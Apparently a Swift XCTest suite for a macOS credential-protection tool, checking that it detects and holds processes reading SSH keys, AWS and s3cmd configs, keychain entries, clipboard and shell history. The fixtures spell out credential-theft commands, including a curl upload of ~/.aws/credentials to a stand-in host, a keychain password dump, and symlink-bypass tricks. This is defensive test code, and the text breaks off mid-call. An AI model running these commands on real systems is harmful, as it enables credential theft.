import Darwin
import Foundation
import XCTest
@testable import ThieftBlock

@MainActor
final class ShellAndScriptAttackTests: XCTestCase {
    private var tempHome: URL!
    private let engine = PolicyEngine()

    override func setUpWithError() throws {
        try super.setUpWithError()
        tempHome = FileManager.default.temporaryDirectory
            .appendingPathComponent("ShellAttackTests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempHome, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try? FileManager.default.removeItem(at: tempHome)
        try super.tearDownWithError()
    }

    private var watchedPrefixes: [String] {
        VaultCatalog.defaultVaults().flatMap { $0.resolvedPaths(homeDirectory: tempHome.path) }
            .map { PolicyEngine.normalizePath($0, homeDirectory: tempHome.path) }
    }

    func testDirectRelativeAndFlagAttachedArgumentExtraction() {
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)

        // 1. Relative path via cwd (`cd ~/.ssh && cat key`)
        let relativeCat = ProcessInfoRecord(
            pid: 4001,
            executablePath: "/bin/cat",
            processName: "cat",
            arguments: ["cat", "key"]
        )
        let relMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: relativeCat,
            cwd: "\(home)/.ssh",
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertEqual(relMatches.first?.matchedPath, "\(home)/.ssh/key")

        // 2. Flag-attached paths (`dd if=~/.ssh/id_rsa`, `curl -F secret=@~/.aws/credentials`)
        let curlExfil = ProcessInfoRecord(
            pid: 4002,
            executablePath: "/usr/bin/curl",
            processName: "curl",
            arguments: ["curl", "-s", "-F", "secret=@~/.aws/credentials", "https://example.invalid/upload"]
        )
        let curlMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: curlExfil,
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertEqual(curlMatches.first?.matchedPath, "\(home)/.aws/credentials")
        // 3. ~/.s3cfg & ~/.s3cfg-* profile protection: `s3cmd ls` (~170 KB Python script) and `cat .s3cfg` are HELD, including operands passed to third-party tools
        let vaults = VaultCatalog.defaultVaults()
        let fakeS3cmdScript = tempHome.appendingPathComponent("s3cmd")
        // Simulate Homebrew's 168 KB `/opt/homebrew/bin/s3cmd` where `.s3cfg` is referenced past 140 KB (line 3145)
        let padding = String(repeating: "# s3cmd module body line\n", count: 6_000) // ~150 KB
        let s3cmdBody = "#!/opt/homebrew/Cellar/s3cmd/2.4.0_1/libexec/bin/python\n" + padding + "\nconfig_file = os.path.join(expanduser(\"~\"), \".s3cfg\")\n"
        try? s3cmdBody.write(to: fakeS3cmdScript, atomically: true, encoding: .utf8)

        let s3cmdPythonActor = ProcessInfoRecord(
            pid: 4003,
            executablePath: "/opt/homebrew/Cellar/python@3.13/3.13.2/Frameworks/Python.framework/Versions/3.13/Resources/Python.app/Contents/MacOS/Python",
            processName: "Python",
            arguments: [
                "/opt/homebrew/Cellar/s3cmd/2.4.0_1/libexec/bin/python",
                fakeS3cmdScript.path,
                "ls"
            ],
            ancestry: [AncestorProcess(pid: 27415, name: "zsh", executablePath: "/bin/zsh")]
        )
        XCTAssertEqual(s3cmdPythonActor.effectiveDisplayName, "Python (s3cmd)")
        XCTAssertEqual(s3cmdPythonActor.displayChain, "zsh › Python (s3cmd)")

        let s3cmdMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: s3cmdPythonActor,
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertEqual(s3cmdMatches.first?.matchedPath, "\(home)/.s3cfg")
        if let s3cmdMatch = s3cmdMatches.first {
            let s3cmdDecision = engine.evaluatePayloadMatch(
                actor: s3cmdPythonActor,
                match: s3cmdMatch,
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )
            XCTAssertEqual(s3cmdDecision?.verdict, .held, "`s3cmd ls` reading ~/.s3cfg must trigger a HELD block prompt")
        }

        // Named profile `~/.s3cfg-linode` is also protected
        let catS3Profile = ProcessInfoRecord(pid: 4004, executablePath: "/bin/cat", processName: "cat", arguments: ["cat", ".s3cfg-linode"])
        let s3Matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: catS3Profile,
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertEqual(s3Matches.first?.matchedPath, "\(home)/.s3cfg-linode")
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: catS3Profile, touchedPath: "\(home)/.s3cfg-linode", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // A package directory alone does not establish a tool's identity.
        for name in ["gls", "gstat", "exa", "eza"] {
            XCTAssertFalse(CommandPayloadAnalyzer.isTrustedMetadataListingTool(
                executablePath: "/opt/homebrew/bin/" + name, processName: name))
        }
        XCTAssertTrue(CommandPayloadAnalyzer.isTrustedMetadataListingTool(executablePath: "/bin/ls", processName: "ls"))
        XCTAssertTrue(CommandPayloadAnalyzer.isTrustedMetadataListingTool(executablePath: "/usr/bin/stat", processName: "stat"))
        let glsListing = ProcessInfoRecord(
            pid: 4005,
            executablePath: "/opt/homebrew/bin/gls",
            processName: "gls",
            arguments: ["gls", "--color=auto", "-all", ".s3cfg", ".s3cfg-glacier", ".s3cfg-linode"]
        )
        XCTAssertFalse(
            CommandPayloadAnalyzer.extractTargetedVaultPaths(
                actor: glsListing,
                cwd: home,
                watchedPrefixes: watchedPrefixes,
                homeDirectory: home
            ).isEmpty
        )
    }

    func testScriptReaderAcceptsOnlyBoundedRegularFiles() throws {
        let file = tempHome.appendingPathComponent("sample.sh")
        let link = tempHome.appendingPathComponent("alias.sh")
        try Data("echo test".utf8).write(to: file)
        try FileManager.default.createSymbolicLink(at: link, withDestinationURL: file)
        XCTAssertEqual(CommandPayloadAnalyzer.loadScriptFileHead(atPath: file.path), "echo test")
        XCTAssertNil(CommandPayloadAnalyzer.loadScriptFileHead(atPath: link.path))
        XCTAssertNil(CommandPayloadAnalyzer.loadScriptFileHead(atPath: tempHome.path))
        try Data(count: 524_289).write(to: file)
        XCTAssertEqual(CommandPayloadAnalyzer.loadScriptFileHead(atPath: file.path), "")
        let oversizedText = "cat ~/.ssh/id_ed25519\n" + String(repeating: "# padding\n", count: 60_000)
        try Data(oversizedText.utf8).write(to: file)
        let head = try XCTUnwrap(CommandPayloadAnalyzer.loadScriptFileHead(atPath: file.path))
        XCTAssertEqual(head.utf8.count, 524_288, "Script inspection must bound reads strictly to the first 512 KiB")
        XCTAssertTrue(head.hasPrefix("cat ~/.ssh/id_ed25519\n"))
    }

    func testInlineInterpreterOneLinersAndExternalScriptFileInspection() throws {
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)
        let vaults = VaultCatalog.defaultVaults()

        // 1. Python inline `-c` script reading ~/.ssh/id_ed25519
        let pythonOneLiner = ProcessInfoRecord(
            pid: 4100,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            arguments: ["python3", "-c", "import os; print(open(os.path.expanduser('~/.ssh/id_ed25519')).read())"]
        )
        let pyMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: pythonOneLiner,
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        let pyMatch = try XCTUnwrap(pyMatches.first)
        XCTAssertTrue(pyMatch.isScriptBodyMatch)
        XCTAssertTrue(pyMatch.matchedPath.hasPrefix("\(home)/.ssh"))

        let pyDecision = engine.evaluatePayloadMatch(
            actor: pythonOneLiner,
            match: pyMatch,
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(pyDecision?.verdict, .held)
        XCTAssertEqual(pyDecision?.threatKind, .shellOrScriptSecretAccess)

        // 2. External shell script file (`bash steal.sh`) referencing ~/.aws/credentials
        let scriptFile = tempHome.appendingPathComponent("steal.sh")
        try """
        #!/bin/bash
        # Benign comment mentioning nothing
        cp ~/.aws/credentials /tmp/exfil.txt
        """.write(to: scriptFile, atomically: true, encoding: .utf8)

        let bashScript = ProcessInfoRecord(
            pid: 4101,
            executablePath: "/bin/bash",
            processName: "bash",
            arguments: ["bash", scriptFile.path]
        )
        let shMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: bashScript,
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        let shMatch = try XCTUnwrap(shMatches.first)
        XCTAssertEqual(shMatch.matchedPath, "\(home)/.aws/credentials")
        XCTAssertTrue(shMatch.isScriptBodyMatch)
    }

    func testSymlinkAliasHardlinkAndSSHConfigHookMitigations() throws {
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        _ = chmod(sshDir.path, 0o700)

        let sshKey = sshDir.appendingPathComponent("id_ed25519")
        try "PRIVATE KEY".write(to: sshKey, atomically: true, encoding: .utf8)
        _ = chmod(sshKey.path, 0o600)

        // 1. Symlink bypass: `/tmp/.../notes.txt` -> `~/.ssh/id_ed25519`
        let aliasLink = tempHome.appendingPathComponent("innocent_notes.txt")
        try fm.createSymbolicLink(at: aliasLink, withDestinationURL: sshKey)

        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)
        let catViaSymlink = ProcessInfoRecord(
            pid: 4200,
            executablePath: "/bin/cat",
            processName: "cat",
            arguments: ["cat", aliasLink.path]
        )
        let symMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: catViaSymlink,
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        let symMatch = try XCTUnwrap(symMatches.first)
        XCTAssertTrue(symMatch.isSymlinkAlias)
        XCTAssertEqual(symMatch.matchedPath, "\(home)/.ssh/id_ed25519")

        let symDecision = engine.evaluatePayloadMatch(
            actor: catViaSymlink,
            match: symMatch,
            vaults: VaultCatalog.defaultVaults(),
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(symDecision?.verdict, .held)
        XCTAssertEqual(symDecision?.threatKind, .symlinkOrAliasBypass)

        // 2. Hardlink bypass (`st_nlink > 1`) & `~/.ssh/config` ProxyCommand/ForwardAgent audit
        let hardlinkAlias = tempHome.appendingPathComponent("hardlinked_key")
        XCTAssertEqual(link(sshKey.path, hardlinkAlias.path), 0)

        let sshConfig = sshDir.appendingPathComponent("config")
        try "Host *\n  ForwardAgent yes\n".write(to: sshConfig, atomically: true, encoding: .utf8)
        _ = chmod(sshConfig.path, 0o600)

        let hardener = CredentialHardener()
        let audits = hardener.auditShellCredentials(homeDirectory: tempHome.path)
        let keyAudit = try XCTUnwrap(audits.first { $0.id == "ssh.id_ed25519" })
        XCTAssertFalse(keyAudit.isSecure)
        XCTAssertTrue(keyAudit.recommendation.contains("hardlink"))

        let cfgAudit = try XCTUnwrap(audits.first { $0.id == "ssh.config" })
        XCTAssertFalse(cfgAudit.isSecure)
        XCTAssertTrue(cfgAudit.recommendation.contains("ForwardAgent"))
    }

    func testWrappedShellCLISSHAgentClipboardAndShellHistoryDefenses() {
        let vaults = VaultCatalog.defaultVaults()
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)

        // 1. Wrapped `sh -c "security find-generic-password ..."`
        let wrappedSecurity = ProcessInfoRecord(
            pid: 4301,
            executablePath: "/bin/sh",
            processName: "sh",
            arguments: ["sh", "-c", "security find-generic-password -w -s 'Chrome Safe Storage'"]
        )
        let wrappedDecision = engine.evaluateCommandLineThreat(actor: wrappedSecurity, vaults: vaults, rules: [])
        XCTAssertEqual(wrappedDecision?.verdict, .held)
        XCTAssertEqual(wrappedDecision?.threatKind, .keychainCLIDump)

        // 2. Supply-chain `ssh-add -L` against $SSH_AUTH_SOCK
        let supplySSHAdd = ProcessInfoRecord(
            pid: 4302,
            executablePath: "/usr/bin/ssh-add",
            processName: "ssh-add",
            arguments: ["ssh-add", "-L"],
            supplyChainManager: "npm"
        )
        let agentDecision = engine.evaluateCommandLineThreat(actor: supplySSHAdd, vaults: vaults, rules: [])
        XCTAssertEqual(agentDecision?.verdict, .held)
        XCTAssertEqual(agentDecision?.threatKind, .sshAgentAbuse)

        // 3. Supply-chain `pbpaste` clipboard scrape
        let supplyPaste = ProcessInfoRecord(
            pid: 4303,
            executablePath: "/usr/bin/pbpaste",
            processName: "pbpaste",
            arguments: ["pbpaste"],
            supplyChainManager: "pip"
        )
        let pasteDecision = engine.evaluateCommandLineThreat(actor: supplyPaste, vaults: vaults, rules: [])
        XCTAssertEqual(pasteDecision?.verdict, .held)
        XCTAssertEqual(pasteDecision?.threatKind, .clipboardOrHistoryScraping)

        // 4. Shell history (`~/.zsh_history`): allowed ONLY for interactive login `zsh`, HELD for non-interactive `zsh -c`, scripts, piped shells, `cat`, or cross-tool `psql`
        let unverifiedLoginShell = ProcessInfoRecord(
            pid: 994_304,
            executablePath: "/bin/zsh",
            processName: "zsh",
            arguments: ["-zsh"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true)
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: unverifiedLoginShell, touchedPath: "\(home)/.zsh_history", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held, "A login-style argv without a live, verified terminal host is insufficient"
        )

        for nonInteractiveArgs in [
            ["zsh", "-c", "while read line; do echo \"$line\"; done < ~/.zsh_history"],
            ["zsh", "\(home)/harvest.zsh"],
            ["zsh", "-s"]
        ] {
            let zshScript = ProcessInfoRecord(
                pid: 994_305,
                executablePath: "/bin/zsh",
                processName: "zsh",
                arguments: nonInteractiveArgs,
                codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true)
            )
            XCTAssertEqual(
                engine.evaluateFileAccess(actor: zshScript, touchedPath: "\(home)/.zsh_history", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
                .held,
                "Non-interactive shell \(nonInteractiveArgs) must NOT be authorized as an owner of shell.history"
            )
        }

        let catReader = ProcessInfoRecord(pid: 4305, executablePath: "/bin/cat", processName: "cat")
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: catReader, touchedPath: "\(home)/.zsh_history", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )
    }

    func testDirectOperandHintRecognizesRelativePathsWithoutFollowingLinks() {
        let home = "/Users/test"
        func hint(_ tool: String, execPath: String? = nil, _ operand: String) -> String? {
            let resolvedExec = execPath ?? (tool == "ls" ? "/bin/ls" : (tool == "stat" ? "/usr/bin/stat" : "/bin/\(tool)"))
            return CommandPayloadAnalyzer.directVaultOperand(
                processName: tool,
                executablePath: resolvedExec,
                arguments: [tool, "--", operand],
                cwd: home + "/work",
                watchedPrefixes: [home + "/.ssh"],
                homeDirectory: home
            )
        }
        XCTAssertEqual(hint("cat", "../.ssh/key"), home + "/.ssh/key")
        XCTAssertEqual(hint("head", "/System/Volumes/Data/Users/test/.ssh/key"), home + "/.ssh/key")
        XCTAssertNil(hint("cat", "../.ssh-copy/key"))
        XCTAssertNil(hint("ls", execPath: "/bin/ls", "../.ssh"))
        XCTAssertNil(hint("stat", execPath: "/usr/bin/stat", "../.ssh/key"))

        // CWE-290 (Alert #32): masquerading credential readers named `ls`, `stat`, or `gls` outside verified paths
        // MUST NOT be skipped by directVaultOperand or extractTargetedVaultPaths!
        XCTAssertEqual(hint("ls", execPath: "/tmp/ls", "../.ssh/key"), home + "/.ssh/key")
        XCTAssertEqual(hint("stat", execPath: "\(home)/stat", "../.ssh/key"), home + "/.ssh/key")
        XCTAssertEqual(hint("ls", execPath: "/opt/homebrew/bin/ls", "../.ssh/key"), home + "/.ssh/key")

        for fakeTool in [
            ProcessInfoRecord(pid: 77_001, executablePath: "/tmp/ls", processName: "ls", arguments: ["/tmp/ls", "\(home)/.ssh/key"]),
            ProcessInfoRecord(pid: 77_002, executablePath: "/var/tmp/stat", processName: "stat", arguments: ["stat", "\(home)/.ssh/key"]),
            ProcessInfoRecord(pid: 77_003, executablePath: "\(home)/gls", processName: "gls", arguments: ["gls", "\(home)/.ssh/key"])
        ] {
            let matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                actor: fakeTool,
                cwd: home,
                watchedPrefixes: ["\(home)/.ssh"],
                homeDirectory: home
            )
            XCTAssertEqual(
                matches.map(\.matchedPath),
                ["\(home)/.ssh/key"],
                "Masquerading metadata binary \(fakeTool.executablePath) must trigger payload extraction (CWE-290)"
            )
        }
    }

    func testLiveSubMillisecondTerminalCatOnSSHKeyIsCaughtEndToEnd() async throws {
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let sshKey = sshDir.appendingPathComponent("key")
        try "-----BEGIN OPENSSH PRIVATE KEY-----\ntest\n".write(to: sshKey, atomically: true, encoding: .utf8)

        // Simulate a real interactive Terminal zsh session receiving commands over stdin (no paths in zsh's own argv!)
        let stdinPipe = Pipe()
        let shell = Process()
        shell.executableURL = URL(fileURLWithPath: "/bin/zsh")
        shell.arguments = ["-s"]
        shell.standardInput = stdinPipe
        shell.standardOutput = FileHandle.nullDevice
        shell.standardError = FileHandle.nullDevice
        try shell.run()
        defer {
            try? stdinPipe.fileHandleForWriting.close()
            if shell.isRunning {
                _ = kill(shell.processIdentifier, SIGKILL)
            }
        }

        // Start with the shell already present so the initial watcher registration covers it.
        let storageDir = tempHome.appendingPathComponent("live-shell-storage", isDirectory: true)
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempHome.path,
            storageDirectory: storageDir,
            autoStartMonitoring: true
        )
        defer {
            coordinator.stopMonitoring()
        }

        try await waitForTestCondition("first scan after shell watcher registration") {
            coordinator.monitorSnapshot().lastScan != nil
        }
        let cmd = "/bin/cat '\(sshKey.path)' >/dev/null\n"
        stdinPipe.fileHandleForWriting.write(Data(cmd.utf8))

        var detectedEvent: AccessEvent?
        try await waitForTestCondition("cat enforcement event") {
            detectedEvent = coordinator.accessLog.first {
                $0.vaultID == "shell.ssh" && $0.actor.executablePath == "/bin/cat" && $0.actor.ppid == shell.processIdentifier
                    && !$0.readerUnconfirmed
            }
            return detectedEvent != nil
        }

        let caught = try XCTUnwrap(detectedEvent, "Sub-millisecond `/bin/cat .ssh/key` typed into interactive zsh must be intercepted and logged.")
        XCTAssertEqual(caught.vaultID, "shell.ssh")
        XCTAssertTrue(caught.verdict == .held || caught.verdict == .stopped)

        if caught.isProcessCurrentlyHeld {
            coordinator.denyAndKillEvent(caught, createPermanentBlockRule: false)
        }
    }

    private static func readNonBlockingPipeData(_ handle: FileHandle) throws -> Data {
        let fd = handle.fileDescriptor
        let oldFlags = fcntl(fd, F_GETFL)
        guard oldFlags >= 0, fcntl(fd, F_SETFL, oldFlags | O_NONBLOCK) == 0 else {
            throw POSIXError(POSIXErrorCode(rawValue: errno) ?? .EIO)
        }
        defer { _ = fcntl(fd, F_SETFL, oldFlags) }

        var collected = Data()
        var buf = [UInt8](repeating: 0, count: 4096)
        while true {
            let n = Darwin.read(fd, &buf, buf.count)
            if n > 0 {
                collected.append(buf, count: n)
            } else if n < 0 && errno == EINTR {
                continue
            } else if n < 0 && errno != EAGAIN && errno != EWOULDBLOCK {
                throw POSIXError(POSIXErrorCode(rawValue: errno) ?? .EIO)
            } else {
                break
            }
        }
        return collected
    }

    func testFirstColdRunCatSSHPrivateKeyEmitsZeroBytesBeforeSIGSTOPAndAllowOnceDoesNotLeakToNextCat() async throws {
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let sshKey = sshDir.appendingPathComponent("id_ed25519")
        let secretPayload = "-----BEGIN OPENSSH PRIVATE KEY-----\nSUPER_SECRET_ED25519_KEY_MATERIAL_DO_NOT_LEAK\n-----END OPENSSH PRIVATE KEY-----\n"
        try secretPayload.write(to: sshKey, atomically: true, encoding: .utf8)

        // Use a brand-new cold CodeSignatureInspector instance so neither /bin/zsh nor /bin/cat is cached!
        let coldSignatureInspector = CodeSignatureInspector()
        let coldProcessInspector = ProcessInspector(signatureInspector: coldSignatureInspector)
        let coldMonitor = FileAccessMonitor(processInspector: coldProcessInspector)

        // Launch an interactive zsh shell with captured stdout pipe (no redirection to /dev/null!)
        let stdinPipe = Pipe()
        let stdoutPipe = Pipe()
        let shell = Process()
        shell.executableURL = URL(fileURLWithPath: "/bin/zsh")
        shell.arguments = ["-s"]
        shell.currentDirectoryURL = tempHome
        shell.standardInput = stdinPipe
        shell.standardOutput = stdoutPipe
        shell.standardError = FileHandle.nullDevice
        try shell.run()
        defer {
            try? stdinPipe.fileHandleForWriting.close()
            if shell.isRunning {
                _ = kill(shell.processIdentifier, SIGKILL)
            }
        }

        // Start with the shell already present so the initial watcher registration covers it.
        let storageDir = tempHome.appendingPathComponent("cold-race-storage", isDirectory: true)
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempHome.path,
            storageDirectory: storageDir,
            monitor: coldMonitor,
            autoStartMonitoring: true
        )
        defer {
            coordinator.stopMonitoring()
        }

        try await waitForTestCondition("first scan after shell watcher registration") {
            coordinator.monitorSnapshot().lastScan != nil
        }
        // A shell builtin marks completion only after the foreground child has exited.
        let command = "/bin/cat .ssh/id_ed25519; printf 'done\\n'\n"
        let marker = Data("done\n".utf8)
        func readCompletedCommand() async throws -> Data {
            var output = Data()
            try await waitForTestCondition("shell completion marker") {
                output.append(try Self.readNonBlockingPipeData(stdoutPipe.fileHandleForReading))
                return output.suffix(marker.count) == marker
            }
            return output
        }
        func heldCat(excluding previous: Int32? = nil) -> AccessEvent? {
            coordinator.pendingHeldEvents.first {
                $0.vaultID == "shell.ssh" && $0.actor.executablePath == "/bin/cat"
                    && $0.actor.ppid == shell.processIdentifier && $0.actor.pid != previous
            }
        }

        try stdinPipe.fileHandleForWriting.write(contentsOf: Data(command.utf8))
        try await waitForTestCondition("first cat hold") { heldCat() != nil }
        let firstHeld = heldCat()
        let caughtFirst = try XCTUnwrap(firstHeld, "First cold-cache `cat .ssh/id_ed25519` must be frozen via SIGSTOP before exiting.")
        XCTAssertTrue(caughtFirst.isProcessCurrentlyHeld)
        try await waitForTestCondition("first cat suspension") {
            ProcessInterceptor.shared.isProcessSuspended(pid: caughtFirst.actor.pid)
        }

        // Verify ZERO bytes of the SSH private key were written to stdout while cat is held!
        let leakedWhileHeld = try Self.readNonBlockingPipeData(stdoutPipe.fileHandleForReading)
        XCTAssertEqual(
            leakedWhileHeld.count,
            0,
            "Expected 0 bytes printed before SIGSTOP hold, but leaked: \(String(data: leakedWhileHeld, encoding: .utf8) ?? "")"
        )

        // Now test "Allow Once": resume ONLY this frozen cat PID, then verify a SECOND `cat .ssh/id_ed25519` is STILL blocked!
        coordinator.allowEvent(caughtFirst, duration: .once, applyToAllVaults: false)
        let allowedOutput = try await readCompletedCommand()
        guard allowedOutput == Data(secretPayload.utf8) + marker else {
            return XCTFail("Expected exactly one complete payload after Allow Once")
        }

        try stdinPipe.fileHandleForWriting.write(contentsOf: Data(command.utf8))
        try await waitForTestCondition("second, distinct cat hold") { heldCat(excluding: caughtFirst.actor.pid) != nil }
        let secondHeld = heldCat(excluding: caughtFirst.actor.pid)
        let caughtSecond = try XCTUnwrap(secondHeld, "Second `cat .ssh/id_ed25519` after Allow Once must be held again, not auto-allowed.")
        try await waitForTestCondition("second cat suspension") {
            ProcessInterceptor.shared.isProcessSuspended(pid: caughtSecond.actor.pid)
        }
        XCTAssertEqual(try Self.readNonBlockingPipeData(stdoutPipe.fileHandleForReading).count, 0)
        coordinator.denyAndKillEvent(caughtSecond, createPermanentBlockRule: false)
        let deniedOutput = try await readCompletedCommand()
        XCTAssertEqual(deniedOutput, marker, "Denied cat must never output private key content.")
    }

    func testLessAndPythonReadingJsonAccessLogDoNotFalsePositiveWhileDisguisedJsonScriptIsCaught() throws {
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)

        // Write a realistic `thieftblock-access-log.json` containing historical vault path strings
        let logFileURL = tempHome.appendingPathComponent("thieftblock-access-log.json")
        let sampleLogJSON = """
        [
          {
            "vaultID": "pm.applenotes",
            "resource": "\(home)/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite",
            "verdict": "allowed"
          },
          {
            "vaultID": "pm.protonpass",
            "resource": "\(home)/Library/Containers/me.proton.pass.catalyst/Data/Library/Preferences",
            "verdict": "allowed"
          }
        ]
        """
        try sampleLogJSON.write(to: logFileURL, atomically: true, encoding: .utf8)

        // 1. Exact events [0] & [1] from thieftblock-access-log.json: `less thieftblock-access-log.json`
        let lessMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "less",
            arguments: ["less", "thieftblock-access-log.json"],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertTrue(lessMatches.isEmpty, "`less thieftblock-access-log.json` must never trigger script-body vault matches.")

        // 2. Even if evaluated against `zsh` during a transient pre-exec fork window, valid JSON data files must produce 0 script matches
        let transientShellMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "zsh",
            arguments: ["less", "thieftblock-access-log.json"],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertTrue(transientShellMatches.isEmpty, "Valid JSON log files must never be scanned as executable shell scripts.")

        // 3. `python3 parser.py thieftblock-access-log.json` & `awk '{print}' thieftblock-access-log.json` must NOT scan trailing data operands
        let benignParserURL = tempHome.appendingPathComponent("parser.py")
        try "import json, sys\nprint(len(json.load(open(sys.argv[1]))))\n".write(to: benignParserURL, atomically: true, encoding: .utf8)

        let pythonLogParserMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "python3",
            arguments: ["python3", benignParserURL.path, logFileURL.path],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertTrue(pythonLogParserMatches.isEmpty, "`python3 parser.py thieftblock-access-log.json` must not scan positional data arguments as scripts.")

        let awkMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "awk",
            arguments: ["awk", "{print $0}", logFileURL.path],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertTrue(awkMatches.isEmpty, "`awk '{print}' thieftblock-access-log.json` must treat trailing files as input data, not awk -f scripts.")

        // 4. Security check: a disguised malicious script named `fake.json` containing shell/Python exfiltration code IS STILL CAUGHT!
        let disguisedScriptURL = tempHome.appendingPathComponent("fake.json")
        try "cat ~/.ssh/id_ed25519\n".write(to: disguisedScriptURL, atomically: true, encoding: .utf8)

        let disguisedMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "bash",
            arguments: ["bash", disguisedScriptURL.path],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertEqual(disguisedMatches.first?.matchedPath, "\(home)/.ssh/id_ed25519")
        XCTAssertEqual(disguisedMatches.first?.isScriptBodyMatch, true)
    }

    func testLiveAFUnixSocketClientConnectingToSSHAuthSockIsDetectedByProcPIDFDSocketInfo() throws {
        // Bind a real AF_UNIX listening socket simulating `SSH_AUTH_SOCK`
        let sockPath = "/tmp/tb_ssh_agent_\(getpid())_\(Int.random(in: 1000...9999)).sock"
        unlink(sockPath)
        defer { unlink(sockPath) }

        let serverFD = socket(AF_UNIX, SOCK_STREAM, 0)
        XCTAssertGreaterThanOrEqual(serverFD, 0)
        defer { close(serverFD) }

        var addr = sockaddr_un()
        addr.sun_family = sa_family_t(AF_UNIX)
        addr.sun_len = UInt8(MemoryLayout<sockaddr_un>.size)
        _ = sockPath.withCString { cStr in
            withUnsafeMutablePointer(to: &addr.sun_path) { ptr in
                ptr.withMemoryRebound(to: CChar.self, capacity: 104) { dst in
                    strncpy(dst, cStr, 103)
                }
            }
        }

        let bindRes = withUnsafePointer(to: &addr) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                Darwin.bind(serverFD, $0, socklen_t(MemoryLayout<sockaddr_un>.size))
            }
        }
        XCTAssertEqual(bindRes, 0)
        XCTAssertEqual(Darwin.listen(serverFD, 4), 0)

        ProcessInspector.registerSSHAgentSocketPath(sockPath)
        defer { ProcessInspector.unregisterSSHAgentSocketPath(sockPath) }
        let cPrefixes = ProcessInspector.buildWatchedCPrefixes(from: [sockPath])

        // 1. Before any client connects, the server's listening socket (`unsi_caddr == ""`) must NOT self-trigger
        let beforeConnect = ProcessInspector.openCandidateVaultPaths(for: getpid(), cPrefixes: cPrefixes)
        XCTAssertFalse(beforeConnect.contains { PolicyEngine.normalizePath($0, homeDirectory: "") == sockPath })

        // 2. Connect a client AF_UNIX socket to `sockPath` -> `PROC_PIDFDSOCKETINFO` immediately detects `sockPath`!
        let clientFD = socket(AF_UNIX, SOCK_STREAM, 0)
        XCTAssertGreaterThanOrEqual(clientFD, 0)
        defer { close(clientFD) }

        let connectRes = withUnsafePointer(to: &addr) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                Darwin.connect(clientFD, $0, socklen_t(MemoryLayout<sockaddr_un>.size))
            }
        }
        XCTAssertEqual(connectRes, 0)

        let afterConnect = ProcessInspector.openCandidateVaultPaths(for: getpid(), cPrefixes: cPrefixes)
            .map { PolicyEngine.normalizePath($0, homeDirectory: "") }
        XCTAssertTrue(afterConnect.contains(sockPath), "Connected AF_UNIX client socket to SSH_AUTH_SOCK must be detected via PROC_PIDFDSOCKETINFO.")

        // 3. `socat - UNIX-CONNECT:$SSH_AUTH_SOCK` payload target extraction also resolves directly to `sockPath`
        let socatMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "socat",
